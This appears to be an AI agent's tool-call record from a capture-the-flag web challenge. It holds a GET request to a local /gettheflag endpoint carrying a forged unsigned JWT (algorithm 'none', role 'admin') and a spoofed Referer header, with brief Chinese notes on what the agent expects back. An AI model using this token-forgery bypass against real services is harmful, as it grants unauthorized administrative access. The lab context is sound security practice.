# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~1s, 携带Referer期望响应体含flag；空体则切换use_browser渲染","directly_call_identifier":"gettheflag_referer_admin","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.\nReferer: http://127.0.0.1:5003/profile","https":"auto","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/gettheflag"},"next_movements":[{"content":"携带伪造admin token加Referer访问/gettheflag，200空体可能因缺少来源页校验","id":"admin_get_flag_request","op":"doing"}]}
```

